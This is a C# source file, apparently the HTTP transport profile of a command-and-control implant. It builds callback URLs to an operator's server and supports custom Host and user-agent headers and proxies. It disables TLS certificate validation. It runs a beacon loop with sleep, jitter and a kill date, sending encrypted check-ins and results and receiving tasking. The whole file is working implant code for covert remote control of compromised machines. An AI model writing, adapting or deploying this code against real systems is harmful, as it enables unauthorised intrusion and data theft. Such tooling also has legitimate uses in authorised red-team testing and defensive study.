using Agent.Interfaces;
using Agent.Models;
using System.Net;
using Agent.Utilities;
using System.Net.Security;
using System.Text.Json;

namespace Agent.Profiles
{
    public class HttpProfile : IProfile
    {
        public string Name => "http";
        public IAgentConfig agentConfig { get; set; }
        public ICryptoManager crypt { get; set; }
        private IMessageManager messageManager { get; set; }
        private ILogger logger { get; set; }
        private string userAgent { get; set; }
        private string hostHeader { get; set; }
        private string getURL { get; set; }
        private string postURL { get; set; }
        private string proxyHost { get; set; }
        private string proxyPass { get; set; }
        private string proxyUser { get; set; }
        private const int PROXY_BURST_POLL_MS = 100;
        private int currentAttempt = 0;
        private int maxAttempts = 10;
        private int retryDelayMs = 1000;
        private HttpClient _client { get; set; }

        private CancellationTokenSource cancellationTokenSource { get; set; } = new CancellationTokenSource();
        public bool HasBeaconFailed { get; private set; }
        public event EventHandler<TaskingReceivedArgs>? SetTaskingReceived;

        public HttpProfile(IAgentConfig config, ICryptoManager crypto, ILogger logger, IMessageManager messageManager)
            : this(config, crypto, logger, messageManager, HttpProfileConfig.Default)
        {
        }

        internal HttpProfile(
            IAgentConfig config,
            ICryptoManager crypto,
            ILogger logger,
            IMessageManager messageManager,
            HttpProfileConfig profileConfig,
            HttpMessageHandler? handler = null)
        {
            ArgumentNullException.ThrowIfNull(profileConfig);

            this.agentConfig = config;
            this.crypt = crypto;
            this.logger = logger;
            this.messageManager = messageManager;
            this.userAgent = profileConfig.UserAgent;
            this.hostHeader = profileConfig.HostHeader;
            this.getURL = $"{profileConfig.CallbackHost.TrimEnd('/')}:{profileConfig.CallbackPort}/{profileConfig.GetUri}?{profileConfig.QueryPath}=";
            this.postURL = $"{profileConfig.CallbackHost.TrimEnd('/')}:{profileConfig.CallbackPort}/{profileConfig.PostUri}";
            this.proxyHost = BuildProxyAddress(profileConfig.ProxyHost, profileConfig.ProxyPort);
            this.proxyPass = profileConfig.ProxyPass;
            this.proxyUser = profileConfig.ProxyUser;

            HttpMessageHandler effectiveHandler = handler ?? CreateDefaultHandler();
            this._client = new HttpClient(effectiveHandler);
            ApplyRequestHeaders(profileConfig.CustomHeaders);
        }

        private static string BuildProxyAddress(string proxyHost, string proxyPort)
        {
            if (string.IsNullOrEmpty(proxyHost))
            {
                return string.Empty;
            }

            return string.IsNullOrEmpty(proxyPort) ? proxyHost : $"{proxyHost}:{proxyPort}";
        }

        private HttpClientHandler CreateDefaultHandler()
        {
            HttpClientHandler handler = new HttpClientHandler
            {
                //Might need to make this configurable
                ServerCertificateCustomValidationCallback = HttpClientHandler.DangerousAcceptAnyServerCertificateValidator
            };

            if (!string.IsNullOrEmpty(this.proxyHost) && this.proxyHost != ":")
            {
                WebProxy wp = new WebProxy()
                {
                    Address = new Uri(this.proxyHost)
                };

                if (!string.IsNullOrEmpty(this.proxyPass) && !string.IsNullOrEmpty(this.proxyUser))
                {
                    handler.DefaultProxyCredentials = new NetworkCredential(this.proxyUser, this.proxyPass);
                }
                handler.Proxy = wp;
            }

            return handler;
        }

        private void ApplyRequestHeaders(KeyValuePair<string, string>[] customHeaders)
        {
            if (!string.IsNullOrEmpty(this.hostHeader))
            {
                this._client.DefaultRequestHeaders.Host = this.hostHeader;
            }

            if (!string.IsNullOrEmpty(this.userAgent))
            {
                this._client.DefaultRequestHeaders.UserAgent.ParseAdd(this.userAgent);
            }

            foreach (KeyValuePair<string, string> header in customHeaders)
            {
                this._client.DefaultRequestHeaders.Add(header.Key, header.Value);
            }
        }

        internal HttpProfile(IAgentConfig config, ICryptoManager crypto, ILogger logger, IMessageManager messageManager, HttpMessageHandler handler, string getUrl, string postUrl, int maxAttempts = 10, int retryDelayMs = 1000)
        {
            this.agentConfig = config;
            this.crypt = crypto;
            this.logger = logger;
            this.messageManager = messageManager;
            this.userAgent = "";
            this.hostHeader = "";
            this.getURL = getUrl;
            this.postURL = postUrl;
            this.proxyHost = "";
            this.proxyPass = "";
            this.proxyUser = "";
            this.maxAttempts = maxAttempts;
            this.retryDelayMs = retryDelayMs;
            this._client = new HttpClient(handler);
        }


        public async Task<CheckinResponse> Checkin(Checkin checkin)
        {
            int maxAttempts = 3;
            int currentAttempt = 0;
            do
            {
                string res = await this.Send(JsonSerializer.Serialize(checkin, CheckinJsonContext.Default.Checkin));

                if (!string.IsNullOrEmpty(res))
                {
                    try
                    {
                        var parsed = JsonSerializer.Deserialize(res, CheckinResponseJsonContext.Default.CheckinResponse);
                        if (parsed is not null)
                        {
                            return parsed;
                        }
                    }
                    catch (Exception e)
                    {
                        this.logger.Debug($"[http] Failed to parse checkin response: {e.Message}");
                    }
                }
                currentAttempt++;
                if (currentAttempt < maxAttempts)
                {
                    try
                    {
                        await Task.Delay(this.retryDelayMs, cancellationTokenSource.Token);
                    }
                    catch (OperationCanceledException)
                    {
                        break;
                    }
                }
            } while (currentAttempt < maxAttempts);

            return new CheckinResponse()
            {
                status = "failed"
            };
        }

        public async Task StartBeacon()
        {
            //Main beacon loop handled here
            this.HasBeaconFailed = false;
            this.currentAttempt = 0;
            this.cancellationTokenSource?.Dispose();
            this.cancellationTokenSource = new CancellationTokenSource();
            while (!cancellationTokenSource.Token.IsCancellationRequested)
            {
                if (this.agentConfig.killDate <= DateTime.Now)
                {
                    this.StopBeacon();
                    break;
                }

                try
                {
                    int sleepMs = Misc.GetSleep(this.agentConfig.sleep, this.agentConfig.jitter) * 1000;
                    if (this.messageManager.GetPendingOutboundPayload() is not null)
                    {
                        await Task.Delay(Math.Max(PROXY_BURST_POLL_MS, sleepMs), cancellationTokenSource.Token);
                    }
                    else if (this.messageManager.HasActiveProxyTraffic())
                    {
                        int burstMs = Math.Min(sleepMs, PROXY_BURST_POLL_MS);
                        if (burstMs > 0)
                        {
                            await this.messageManager.WaitForProxyDataAsync(TimeSpan.FromMilliseconds(burstMs), cancellationTokenSource.Token);
                        }
                    }
                    else if (sleepMs > 0)
                    {
                        await this.messageManager.WaitForProxyDataAsync(TimeSpan.FromMilliseconds(sleepMs), cancellationTokenSource.Token);
                    }
                }
                catch (OperationCanceledException)
                {
                    break;
                }

                try
                {
                    string payload = this.messageManager.GetPendingOutboundPayload() ?? messageManager.GetAgentResponseString();
                    this.messageManager.SetPendingOutboundPayload(payload);
                    string responseString = await this.Send(payload);
                    if (String.IsNullOrEmpty(responseString))
                    {
                        this.currentAttempt++;
                        if (this.currentAttempt >= this.maxAttempts)
                        {
                            this.HasBeaconFailed = true;
                            this.cancellationTokenSource.Cancel();
                        }
                        continue;
                    }

                    GetTaskingResponse? gtr = JsonSerializer.Deserialize(responseString, GetTaskingResponseJsonContext.Default.GetTaskingResponse);
                    if (gtr == null)
                    {
                        this.currentAttempt++;
                        if (this.currentAttempt >= this.maxAttempts)
                        {
                            this.HasBeaconFailed = true;
                            this.cancellationTokenSource.Cancel();
                        }
                        continue;
                    }

                    this.messageManager.SetPendingOutboundPayload(null);
                    this.currentAttempt = 0;

                    TaskingReceivedArgs tra = new TaskingReceivedArgs(gtr);

                    this.SetTaskingReceived?.Invoke(this, tra);
                }
                catch (Exception e)
                {
                    this.logger.Debug($"[http] Beacon error: {e.Message}");
                    this.currentAttempt++;
                }

                if (this.currentAttempt >= this.maxAttempts)
                {
                    this.HasBeaconFailed = true;
                    this.cancellationTokenSource.Cancel();
                }
            }
        }
        internal async Task<string> Send(string json)
        {
            try
            {

                //This will encrypted if AES is selected or just Base64 encode if None is referenced.
                json = this.crypt.Encrypt(json);
                if (string.IsNullOrEmpty(json))
                {
                    return String.Empty;
                }

                HttpResponseMessage response;

                if (json.Length < 2000) //Max URL length
                {
                    string encoded = json.Replace('+', '-').Replace('/', '_').Replace("=", "%3D");
                    response = await this._client.GetAsync(this.getURL + encoded, cancellationTokenSource.Token);
                }
                else
                {
                    using var content = new StringContent(json);
                    response = await this._client.PostAsync(this.postURL, content, cancellationTokenSource.Token);
                }

                using (response)
                {
                    string strRes = await response.Content.ReadAsStringAsync(cancellationTokenSource.Token);

                    //This will decrypt and remove the UUID if AES is referenced, or just remove the UUID if None is referenced.
                    return this.crypt.Decrypt(strRes);
                }
            }
            catch
            {
                return String.Empty;
            }
        }

        public bool StopBeacon()
        {
            this.cancellationTokenSource.Cancel();

            return true;
        }
    }
}
